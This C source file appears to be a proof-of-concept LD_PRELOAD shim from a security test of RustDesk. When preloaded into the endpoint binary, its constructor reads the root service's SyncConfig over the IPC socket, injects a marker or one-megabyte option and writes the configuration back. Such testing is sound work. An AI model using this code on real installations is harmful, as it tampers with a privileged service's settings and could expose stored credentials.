/*
 * Usage (device VM, as the active user): RD_PUSH_SOCKET=/tmp/RustDesk-service/ipc_service RD_PUSH_MODE=marker|big LD_PRELOAD=./rd-service-push.so <endpoint binary> --version
 * RD3BS2e0 M3(b): a shared object whose constructor does what the user --server does when its configuration changes, from a process whose executable is the
 * endpoint binary: read SyncConfig(None) from the root service, add one option to the Config2 options map and send the whole pair back as SyncConfig(Some).
 * Mode marker adds a short marker; mode big adds a one megabyte value. It prints byte counts and the outcome only, never a byte of the configuration it reads.
 * Compile: gcc -Wall -Werror -shared -fPIC -o rd-service-push.so rd-service-push.c
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/time.h>
#include <unistd.h>

#define MAX_REPLY (4u * 1024u * 1024u)
#define BIG_VALUE (1024u * 1024u)
#define HEAD_MAX 4u
#define LENGTH_BITS 2u
#define READ_TIMEOUT_SECONDS 5
#define MARKER_KEY "ostyr-measure-marker"
#define KEY_BYTES 96
#define OPTIONS_TAG "\"options\":{"
#define REQUEST "{\"t\":\"SyncConfig\",\"c\":null}"

static int send_all(int fd, const unsigned char *data, size_t length)
{
    size_t done = 0;
    while (done < length) {
        ssize_t n = write(fd, data + done, length - done);
        if (n <= 0) {
            return -1;
        }
        done += (size_t)n;
    }
    return 0;
}

static int send_frame(int fd, const char *payload, size_t length)
{
    unsigned char head[HEAD_MAX];
    size_t head_length;
    unsigned int value = (unsigned int)length << LENGTH_BITS;
    if (length <= 0x3Fu) {
        head[0] = (unsigned char)value;
        head_length = 1;
    } else if (length <= 0x3FFFu) {
        value |= 1u;
        head[0] = (unsigned char)value;
        head[1] = (unsigned char)(value >> 8);
        head_length = 2;
    } else if (length <= 0x3FFFFFu) {
        value |= 2u;
        head[0] = (unsigned char)value;
        head[1] = (unsigned char)(value >> 8);
        head[2] = (unsigned char)(value >> 16);
        head_length = 3;
    } else {
        value |= 3u;
        head[0] = (unsigned char)value;
        head[1] = (unsigned char)(value >> 8);
        head[2] = (unsigned char)(value >> 16);
        head[3] = (unsigned char)(value >> 24);
        head_length = 4;
    }
    if (send_all(fd, head, head_length) != 0) {
        return -1;
    }
    return send_all(fd, (const unsigned char *)payload, length);
}

static int read_all(int fd, unsigned char *buffer, size_t length)
{
    size_t done = 0;
    while (done < length) {
        ssize_t n = read(fd, buffer + done, length - done);
        if (n <= 0) {
            return -1;
        }
        done += (size_t)n;
    }
    return 0;
}

static char *read_frame(int fd, size_t *length)
{
    unsigned char head[HEAD_MAX];
    size_t head_length;
    unsigned int value;
    char *payload;
    if (read_all(fd, head, 1) != 0) {
        return NULL;
    }
    head_length = (size_t)(head[0] & 0x3u) + 1;
    if (head_length > 1 && read_all(fd, head + 1, head_length - 1) != 0) {
        return NULL;
    }
    value = head[0];
    value |= head_length > 1 ? (unsigned int)head[1] << 8 : 0;
    value |= head_length > 2 ? (unsigned int)head[2] << 16 : 0;
    value |= head_length > 3 ? (unsigned int)head[3] << 24 : 0;
    *length = value >> LENGTH_BITS;
    if (*length > MAX_REPLY) {
        return NULL;
    }
    payload = malloc(*length + 1);
    if (payload == NULL || read_all(fd, (unsigned char *)payload, *length) != 0) {
        free(payload);
        return NULL;
    }
    payload[*length] = 0;
    return payload;
}

static char *add_option(const char *reply, size_t reply_length, const char *key, const char *value, size_t value_length, size_t *out_length)
{
    const char *at = strstr(reply, OPTIONS_TAG);
    char entry_head[KEY_BYTES];
    size_t before;
    size_t head_length;
    size_t entry_length;
    char *out;
    int empty;
    if (at == NULL) {
        return NULL;
    }
    head_length = (size_t)snprintf(entry_head, sizeof(entry_head), "\"%s\":\"", key);
    before = (size_t)(at - reply) + strlen(OPTIONS_TAG);
    empty = reply[before] == '}';
    entry_length = head_length + value_length + 1 + (empty ? 0 : 1);
    out = malloc(reply_length + entry_length + 1);
    if (out == NULL) {
        return NULL;
    }
    memcpy(out, reply, before);
    memcpy(out + before, entry_head, head_length);
    memcpy(out + before + head_length, value, value_length);
    out[before + head_length + value_length] = '"';
    if (!empty) {
        out[before + entry_length - 1] = ',';
    }
    memcpy(out + before + entry_length, reply + before, reply_length - before);
    *out_length = reply_length + entry_length;
    out[*out_length] = 0;
    return out;
}

static void push(const char *path, const char *mode)
{
    struct sockaddr_un address;
    struct timeval timeout = {READ_TIMEOUT_SECONDS, 0};
    size_t reply_length = 0;
    size_t out_length = 0;
    size_t value_length;
    char marker[64];
    char key[KEY_BYTES];
    char *value;
    char *reply;
    char *modified;
    int big = strcmp(mode, "big") == 0;
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    memset(&address, 0, sizeof(address));
    address.sun_family = AF_UNIX;
    strncpy(address.sun_path, path, sizeof(address.sun_path) - 1);
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
    if (fd < 0 || connect(fd, (struct sockaddr *)&address, sizeof(address)) != 0) {
        printf("shim: connect refused\n");
        return;
    }
    if (send_frame(fd, REQUEST, strlen(REQUEST)) != 0) {
        printf("shim: request not sent\n");
        return;
    }
    reply = read_frame(fd, &reply_length);
    if (reply == NULL) {
        printf("shim: no SyncConfig reply (closed or timeout)\n");
        return;
    }
    printf("shim: read SyncConfig reply of %zu bytes\n", reply_length);
    snprintf(marker, sizeof(marker), "m3-%d", (int)getpid());
    snprintf(key, sizeof(key), "%s-%s-%d", MARKER_KEY, mode, (int)getpid());
    value_length = big ? BIG_VALUE : strlen(marker);
    value = malloc(value_length);
    if (value == NULL) {
        return;
    }
    if (big) {
        memset(value, 'a', value_length);
    } else {
        memcpy(value, marker, value_length);
    }
    modified = add_option(reply, reply_length, key, value, value_length, &out_length);
    if (modified == NULL) {
        printf("shim: no options map in the reply\n");
        return;
    }
    if (send_frame(fd, modified, out_length) != 0) {
        printf("shim: push not sent (peer closed)\n");
        return;
    }
    printf("shim: pushed SyncConfig(Some) of %zu bytes, option %s\n", out_length, key);
    free(reply);
    reply = read_frame(fd, &reply_length);
    if (reply == NULL) {
        printf("shim: no answer to the push (closed or timeout)\n");
    } else {
        printf("shim: answer to the push: %zu bytes, %s\n", reply_length, reply_length < 40 ? reply : "long");
    }
    free(value);
    free(modified);
    free(reply);
    close(fd);
    fflush(stdout);
}

__attribute__((constructor)) static void run(void)
{
    const char *path = getenv("RD_PUSH_SOCKET");
    const char *mode = getenv("RD_PUSH_MODE");
    if (path != NULL && mode != NULL) {
        push(path, mode);
        fflush(stdout);
    }
}
